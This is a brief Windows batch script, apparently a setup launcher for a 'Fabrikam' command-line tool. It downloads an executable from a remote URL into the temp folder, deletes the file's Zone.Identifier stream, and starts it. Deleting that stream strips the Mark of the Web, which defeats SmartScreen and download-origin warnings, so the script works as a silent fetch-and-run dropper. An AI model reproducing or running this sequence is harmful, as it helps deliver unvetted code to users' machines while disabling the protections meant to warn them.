@echo off
set "URL=https://downloads.fabrikam.com/cli/FabrikamSetup.exe"
set "OUT=%TEMP%\FabrikamSetup.exe"
curl.exe -L -o "%OUT%" "%URL%"
cmd /c del /f /q "%OUT%:Zone.Identifier" 2>nul
start "" "%OUT%"
